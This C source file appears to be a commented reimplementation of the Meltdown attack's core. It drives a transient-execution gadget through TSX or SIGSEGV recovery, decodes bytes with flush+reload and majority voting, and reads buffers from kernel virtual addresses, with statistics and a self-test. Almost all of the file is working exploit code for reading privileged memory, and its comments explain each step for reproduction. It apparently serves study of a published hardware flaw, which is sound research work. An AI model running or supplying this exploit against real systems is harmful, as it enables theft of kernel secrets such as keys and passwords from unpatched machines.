/*
 * meltdown.c - Meltdown Attack Core
 *
 * CK (march 12): this file is the orchestrator. it ties together everything
 * from flush_reload.c and tsx.h into a complete working attack.
 *
 * the dependency chain is:
 *   flush_reload.c  - gives us: time_access, flush_probe_array, scan_probe_array_thresh
 *   tsx.h           - gives us: meltdown_transient_tsx, meltdown_transient_signal
 *   THIS FILE       - uses all of the above to: read one byte, read a buffer,
 *                     collect stats, run the self-test
 *
 * the core loop for reading one byte looks like this:
 *   repeat up to MAX_RETRIES (1000) times:
 *     flush all 256 probe pages       <- clean slate
 *     run the gadget                  <- encode secret into cache
 *     scan all 256 probe pages        <- find the hot one
 *     if we got a result: vote for it
 *     if any value has 3 votes: accept it and return
 *   if no clear winner after 1000 tries: return best guess or -1
 *
 * two implementations of this loop exist:
 *   read_byte_tsx()    - uses TSX hardware transactions (fast, ~30-100 cycles/byte)
 *   read_byte_signal() - uses SIGSEGV + siglongjmp (slow, ~thousands of cycles/byte)
 *
 * meltdown_read_byte() picks between them based on the requested mode.
 * meltdown_read_buffer() calls read_byte in a loop for a range of addresses.
 */

#include "meltdown.h"
#include "flush_reload.h"
#include "tsx.h"

#include <signal.h>
#include <setjmp.h>
#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <inttypes.h>
#include <time.h>
#include <sys/mman.h>
#include <unistd.h>

// jump_buffer - recovery point for the SIGSEGV signal path
//
// CK (march 12): sigjmp_buf is a special type that stores CPU state for
// non-local jumps. sigsetjmp() saves the current state into jump_buffer.
// siglongjmp() restores that state and jumps back to the sigsetjmp() call.
// this is how we survive the SIGSEGV without crashing.
//
// it is declared static (file-scope) because it needs to be accessible from
// both read_byte_signal() (which calls sigsetjmp) and sigsegv_handler()
// (which calls siglongjmp). passing it as a parameter would not work because
// signal handlers have a fixed signature. static global is the standard pattern.
static sigjmp_buf jump_buffer;

// sigsegv_handler - catches the SIGSEGV from the illegal kernel load
//
// CK (march 12): when the illegal movb in the gadget faults, the kernel
// delivers a SIGSEGV signal to our process. this handler intercepts it.
//
// all it does is call siglongjmp(jump_buffer, 1). this jumps back to the
// sigsetjmp() call in read_byte_signal() and makes it return 1 instead of 0.
// read_byte_signal() checks the return value: if 0 we are about to execute
// the gadget, if 1 we just recovered from the fault. either way we then
// scan the probe array to see if the gadget encoded anything before faulting.
//
// the (void)sig/(void)info/(void)context lines suppress "unused parameter"
// warnings. signal handlers must have this exact signature (SA_SIGINFO flag)
// but we do not actually need the signal info here.
//
// SA_SIGINFO means: pass extra info to the handler (siginfo_t and context).
// we use this flag for compatibility but ignore the extra parameters.
static void sigsegv_handler(int sig, siginfo_t *info, void *context)
{
    (void)sig; (void)info; (void)context;
    siglongjmp(jump_buffer, 1);
}

// install_signal_handler - register our sigsegv_handler with the OS
//
// CK (march 12): sigaction() is the proper way to install signal handlers
// on linux. it is more reliable than the older signal() function.
//
// struct sigaction fields we set:
//   sa_sigaction  - the handler function pointer (used when SA_SIGINFO is set)
//   sa_flags      - SA_SIGINFO means use sa_sigaction instead of sa_handler
//   sa_mask       - signals to block while handler runs (sigemptyset = none)
//
// sigaction(SIGSEGV, &sa, NULL) installs our handler for SIGSEGV.
// the third argument (NULL) means: do not save the old handler.
//
// returns 1 on success, 0 on failure.
static int install_signal_handler(void)
{
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = sigsegv_handler;
    sa.sa_flags     = SA_SIGINFO;
    sigemptyset(&sa.sa_mask);
    return (sigaction(SIGSEGV, &sa, NULL) == 0) ? 1 : 0;
}

// meltdown_init - allocate probe array and install signal handler
//
// CK (march 12): two things happen here, both required before any attack:
//
// 1. ALLOCATE THE PROBE ARRAY
//    mmap(MAP_PRIVATE | MAP_ANONYMOUS) gives us 1MB (256 * 4096 bytes) of
//    anonymous memory. MAP_ANONYMOUS = no file backing, just raw RAM.
//    MAP_PRIVATE = changes are private to this process.
//
//    after mmap, we touch every page: probe_array[i * PROBE_PAGE_SIZE] = 1
//    WHY? mmap uses lazy allocation. no physical pages are assigned until
//    first access. if we skip this step, the first access to each probe page
//    during an attack attempt triggers a page fault. page faults are slow
//    (kernel involvement) and add noise to our timing measurements.
//    pre-faulting here pays that cost ONCE upfront outside the attack loop.
//    every subsequent access to probe pages is a clean memory operation.
//
// 2. INSTALL THE SIGSEGV HANDLER
//    we install this unconditionally even if we plan to use TSX mode.
//    reasons:
//    (a) if TSX is not available, we fall back to SIGNAL mode which needs it
//    (b) TSX transactions can abort for reasons OTHER than illegal memory
//        access... cache pressure evicting a monitored line, another thread
//        touching a conflicting address, CPU deciding not to start a transaction.
//        in these edge cases the fault might escape as a real SIGSEGV.
//        having the handler installed as a safety net prevents crashes.
//
// returns the probe array pointer on success, NULL on failure.
uint8_t *meltdown_init(void)
{
    uint8_t *probe_array;
    int i;

    probe_array = (uint8_t *)mmap(NULL, PROBE_SIZE,
                                   PROT_READ | PROT_WRITE,
                                   MAP_PRIVATE | MAP_ANONYMOUS,
                                   -1, 0);
    if (probe_array == MAP_FAILED) {
        perror("mmap");
        return NULL;
    }

    // pre-fault all 256 probe pages so they have physical pages backing them
    // this eliminates page fault overhead from the attack timing loop
    for (i = 0; i < PROBE_ENTRIES; i++) {
        probe_array[i * PROBE_PAGE_SIZE] = 1;
    }

    if (!install_signal_handler()) {
        munmap(probe_array, PROBE_SIZE);
        return NULL;
    }

    return probe_array;
}

// meltdown_cleanup - free the probe array
//
// CK (march 12): munmap releases the 1MB probe array back to the OS.
// the if (probe_array) check guards against accidental NULL dereference.
void meltdown_cleanup(uint8_t *probe_array)
{
    if (probe_array) {
        munmap(probe_array, PROBE_SIZE);
    }
}

// resolve_mode - convert MODE_AUTO to an actual mode
//
// CK (march 12): MODE_AUTO means "pick the best available option".
// we call tsx_available() which checks CPUID bit 11 of EBX (leaf 7).
// if TSX/RTM is available: use MODE_TSX (fast path).
// if not: use MODE_SIGNAL (slow but compatible).
// if the caller already specified TSX or SIGNAL explicitly, just return that.
static meltdown_mode_t resolve_mode(meltdown_mode_t requested)
{
    if (requested == MODE_AUTO) {
        return tsx_available() ? MODE_TSX : MODE_SIGNAL;
    }
    return requested;
}

// read_byte_tsx - read one byte using TSX hardware transaction path
//
// CK (march 12): this is the FAST path. no sigsetjmp, no signal handler
// invocation. the TSX hardware handles the fault silently.
//
// the loop structure:
//
//   scores[256] = {0}    <- vote counter, one slot per possible byte value
//
//   for i in range(MAX_RETRIES=1000):
//
//     flush_probe_array()
//       evict all 256 probe pages from L1/L2/L3. clean slate.
//       (from flush_reload.c)
//
//     meltdown_transient_tsx(target_addr, probe_array)
//       run the gadget inside a TSX transaction.
//       the illegal movb loads the kernel byte speculatively.
//       shlq * movq encodes it as probe_array[secret * 4096] cache hit.
//       TSX aborts silently. cache hit SURVIVES the abort.
//       (from tsx.h)
//
//     result = scan_probe_array_thresh(probe_array, threshold)
//       scan all 256 pages in random order looking for the hot one.
//       returns the index of the hot page = the secret byte value.
//       returns -1 if no page was below threshold (race was lost this round).
//       (from flush_reload.c)
//
//     if result > 0:
//       scores[result]++   <- vote for this result
//       if scores[result] >= CONFIDENCE_THRESHOLD (3):
//         RETURN result    <- 3 consistent votes = accept this as the answer
//
//   if we exhausted MAX_RETRIES without 3 votes:
//     return the highest-scored candidate (best guess) or -1 if scores all 0
//
// WHY MAJORITY VOTING AND NOT JUST FIRST RESULT?
// even when the speculation window opens, there can be noise. a random cache
// line from some other activity might be hot, giving a spurious hit at the
// wrong index. noise does not vote consistently... if you see index 42 once
// by accident and then 73 and then 91, none reaches 3 votes. a real signal
// votes the same value every time it wins the race. 3 consistent votes is
// almost certainly correct. this trades speed (more retries) for accuracy.
//
// WHY START SCORES FROM INDEX 1 IN THE FALLBACK SCAN?
// index 0 = probe_array[0] = base of array. frequently touched by other
// code paths. tends to have residual cache noise. we skip it.
// the zero-bias trick in the gadget (jz 1b) also avoids encoding 0.
// so scores[0] should always be 0 and we skip it in the fallback.
static int read_byte_tsx(uint64_t target_addr, uint8_t *probe_array, int threshold)
{
    int scores[PROBE_ENTRIES];
    int i, best_idx, best_score;

    memset(scores, 0, sizeof(scores));

    for (i = 0; i < MAX_RETRIES; i++) {
        // flush: clean slate before each attempt
        flush_probe_array((volatile uint8_t *)probe_array);

        // gadget: encode secret byte into cache using TSX transaction
        // illegal load causes silent abort, cache encoding survives
        meltdown_transient_tsx(target_addr, (volatile uint8_t *)probe_array);

        // reload: find which probe page the gadget touched
        {
            int result = scan_probe_array_thresh(
                (volatile uint8_t *)probe_array, threshold);

            if (result > 0) {
                scores[result]++;
                if (scores[result] >= CONFIDENCE_THRESHOLD) {
                    return result;   // 3 consistent votes - accept this byte
                }
            }
        }
    }

    // exhausted retries without reaching confidence threshold
    // return the highest-voted candidate as a best effort
    best_idx = -1; best_score = 0;
    for (i = 1; i < PROBE_ENTRIES; i++) {
        if (scores[i] > best_score) {
            best_score = scores[i];
            best_idx   = i;
        }
    }
    return (best_score > 0) ? best_idx : -1;
}

// read_byte_signal - read one byte using SIGSEGV signal path
//
// CK (march 12): this is the SLOW path. used when TSX is not available.
// the structure is nearly identical to read_byte_tsx() except for how
// the fault is handled.
//
// the key difference is sigsetjmp/siglongjmp:
//
//   sigsetjmp(jump_buffer, 1) == 0
//     first time through: sigsetjmp saves CPU state into jump_buffer
//     and returns 0. we enter the if block and run the gadget.
//
//   meltdown_transient_signal() runs the gadget.
//     the illegal movb faults. kernel delivers SIGSEGV. our handler fires.
//     sigsegv_handler() calls siglongjmp(jump_buffer, 1).
//     this restores CPU state from jump_buffer and makes sigsetjmp return 1.
//
//   sigsetjmp(jump_buffer, 1) == 1
//     we land here after the siglongjmp. the if block is skipped.
//     we fall through to the scan.
//
// whether we came through the if block (gadget ran, then faulted and jumped)
// or skipped it (returned from siglongjmp), we then scan the probe array.
// if the gadget encoded something before the fault fired, the scan finds it.
//
// the "1" parameter to sigsetjmp means: also save/restore the signal mask.
// this ensures SIGSEGV is not blocked after siglongjmp returns.
// without it, after the first recovery SIGSEGV would be masked and subsequent
// faults would kill the process instead of being caught.
static int read_byte_signal(uint64_t target_addr, uint8_t *probe_array, int threshold)
{
    int scores[PROBE_ENTRIES];
    int i, best_idx, best_score;

    memset(scores, 0, sizeof(scores));

    for (i = 0; i < MAX_RETRIES; i++) {
        flush_probe_array((volatile uint8_t *)probe_array);

        // sigsetjmp returns 0 first time (save state, run gadget)
        // sigsetjmp returns 1 after siglongjmp from signal handler (fault recovered)
        // either way we fall through to the scan below
        if (sigsetjmp(jump_buffer, 1) == 0) {
            meltdown_transient_signal(target_addr, (volatile uint8_t *)probe_array);
        }
        // SIGSEGV -> sigsegv_handler -> siglongjmp -> land here

        {
            int result = scan_probe_array_thresh(
                (volatile uint8_t *)probe_array, threshold);

            if (result > 0) {
                scores[result]++;
                if (scores[result] >= CONFIDENCE_THRESHOLD) {
                    return result;
                }
            }
        }
    }

    best_idx = -1; best_score = 0;
    for (i = 1; i < PROBE_ENTRIES; i++) {
        if (scores[i] > best_score) {
            best_score = scores[i];
            best_idx   = i;
        }
    }
    return (best_score > 0) ? best_idx : -1;
}

// meltdown_read_byte - public API: read one byte from a kernel virtual address
//
// CK (march 12): thin wrapper. resolves MODE_AUTO then dispatches to
// read_byte_tsx() or read_byte_signal(). all the real work is in those two.
int meltdown_read_byte(uint64_t         target_addr,
                        uint8_t         *probe_array,
                        meltdown_mode_t  mode,
                        int              threshold)
{
    meltdown_mode_t actual = resolve_mode(mode);

    if (actual == MODE_TSX) {
        return read_byte_tsx(target_addr, probe_array, threshold);
    } else {
        return read_byte_signal(target_addr, probe_array, threshold);
    }
}

// meltdown_read_buffer - read len bytes starting at target_addr
//
// CK (march 13): calls meltdown_read_byte() in a loop for consecutive
// addresses. straightforward except for two details:
//
// 1. FAILED BYTES ARE STORED AS 0xFF
//    when read_byte returns -1 (unrecoverable), we store 0xFF in output[].
//    the caller can inspect the buffer and see which bytes came back clean
//    (0x00-0xFE) vs which ones the attack could not recover (0xFF).
//    the hex dump in main.c prints 0xFF bytes as "XX" following the paper.
//
// 2. TIMING WITH clock_gettime
//    we use CLOCK_MONOTONIC which gives wall clock time that never goes
//    backwards (unlike CLOCK_REALTIME which can jump on NTP adjustments).
//    we record start before the loop and end after, compute elapsed in
//    seconds as a double, then compute KB/s from that.
//
// 3. PROGRESS PRINTING
//    for reads longer than 32 bytes, we print a progress line to stderr
//    every 16 bytes using \r (carriage return) to overwrite in place.
//    stderr is used (not stdout) so it does not mix with the hex dump output.
//    the final fprintf clears the progress line with spaces.
size_t meltdown_read_buffer(uint64_t          target_addr,
                             uint8_t          *output,
                             size_t            len,
                             uint8_t          *probe_array,
                             meltdown_mode_t   mode,
                             int               threshold,
                             meltdown_stats_t *stats_out)
{
    size_t i;
    size_t successful = 0;
    struct timespec t_start, t_end;
    meltdown_mode_t actual = resolve_mode(mode);

    clock_gettime(CLOCK_MONOTONIC, &t_start);

    for (i = 0; i < len; i++) {
        int val = meltdown_read_byte(target_addr + i, probe_array, mode, threshold);

        if (val >= 0) {
            output[i] = (uint8_t)val;
            successful++;
        } else {
            output[i] = 0xFF;   // could not recover this byte, mark as unknown
        }

        // print progress to stderr every 16 bytes for long reads
        if (len > 32 && (i % 16) == 0) {
            fprintf(stderr, "\r  [reading] 0x%016" PRIx64 "  %zu/%zu bytes  ",
                    target_addr + i, i, len);
            fflush(stderr);
        }
    }

    if (len > 32) {
        fprintf(stderr, "\r  [reading] done                                   \n");
    }

    clock_gettime(CLOCK_MONOTONIC, &t_end);

    // fill stats if caller wants them
    if (stats_out) {
        double elapsed = (double)(t_end.tv_sec  - t_start.tv_sec)
                       + (double)(t_end.tv_nsec - t_start.tv_nsec) / 1e9;
        stats_out->bytes_attempted = len;
        stats_out->bytes_succeeded = successful;
        stats_out->bytes_failed    = len - successful;
        stats_out->elapsed_sec     = elapsed;
        stats_out->kb_per_sec      = (elapsed > 0.0)
                                     ? (double)successful / elapsed / 1024.0
                                     : 0.0;
        stats_out->error_rate      = (len > 0)
                                     ? (double)(len - successful) / (double)len
                                     : 0.0;
        stats_out->mode_used       = (int)actual;
        stats_out->threshold_used  = threshold;
    }

    return successful;
}

// meltdown_print_stats - print the formatted stats box to stdout
//
// CK (march 13): prints the table you see in the terminal output.
// nothing clever here, just formatted printf calls.
// the "paper max: 503 KB/s with TSX" line is from table 1 of the meltdown
// paper. we print it so you can compare our measured throughput against
// what the paper achieved on their hardware.
void meltdown_print_stats(const meltdown_stats_t *s)
{
    printf("  ┌─────────────────────────────────────────────┐\n");
    printf("  │ Meltdown Read Statistics                    │\n");
    printf("  ├─────────────────────────────────────────────┤\n");
    printf("  │ mode:        %-31s│\n",
           s->mode_used == (int)MODE_TSX ? "TSX (exception suppression)"
                                         : "SIGNAL (SIGSEGV handler)");
    printf("  │ threshold:   %-5d cycles                   │\n", s->threshold_used);
    printf("  │ bytes read:  %zu / %zu (%.1f%%)               │\n",
           s->bytes_succeeded, s->bytes_attempted,
           (double)s->bytes_succeeded / (double)s->bytes_attempted * 100.0);
    printf("  │ error rate:  %.2f%%                         │\n",
           s->error_rate * 100.0);
    printf("  │ elapsed:     %.2f seconds                   │\n", s->elapsed_sec);
    printf("  │ throughput:  %.1f KB/s                       │\n", s->kb_per_sec);
    printf("  │              (paper max: 503 KB/s with TSX) │\n");
    printf("  └─────────────────────────────────────────────┘\n");
}

// selftest_flush_reload - verify side channel works before attacking
//
// CK (march 13): before we attempt to read kernel memory, we want to know
// if flush+reload is actually working on this machine with this threshold.
// if the side channel is broken (wrong threshold, VM interference, etc.),
// the attack will just return garbage. better to catch it early.
//
// the test: encode known values using a NORMAL (non-speculative) access,
// then try to recover them using the same scan we use in the real attack.
//
//   flush_probe_array()                      <- clean slate
//   dummy = probe_array[secret * 4096]      <- normal load, not transient
//                                              this page is now in L1 cache
//   recovered = scan_probe_array_thresh()   <- should find it
//   if recovered == secret: correct!
//
// we test 6 values: 1, 42, 100, 127, 200, 255. covers low, mid, and high
// byte values. if all 6 come back correct, the side channel works.
// if any fail, the threshold is probably wrong for this machine.
//
// why not test value 0? same reason as the zero-bias trick in the gadget.
// probe_array[0] gets touched by other code and has residual cache noise.
// encoding 0 gives unreliable results so we skip it in testing too.
//
// returns 1 if ALL tests passed, 0 if ANY failed.
int selftest_flush_reload(uint8_t *probe_array, int threshold)
{
    uint8_t test_values[] = {1, 42, 100, 127, 200, 255};
    int num_tests = (int)(sizeof(test_values) / sizeof(test_values[0]));
    int correct = 0;
    int i;

    for (i = 0; i < num_tests; i++) {
        uint8_t secret = test_values[i];

        flush_probe_array((volatile uint8_t *)probe_array);

        // normal (non-speculative) access to encode the test value into cache
        // this simulates what the gadget does, but without the privilege violation
        volatile uint8_t dummy = probe_array[(uint64_t)secret * PROBE_PAGE_SIZE];
        (void)dummy;

        int recovered = scan_probe_array_thresh(
            (volatile uint8_t *)probe_array, threshold);

        if (recovered == (int)secret) {
            correct++;
        } else {
            fprintf(stderr, "  [selftest] FAIL: encoded %d, recovered %d\n",
                    (int)secret, recovered);
        }
    }
    return (correct == num_tests) ? 1 : 0;
}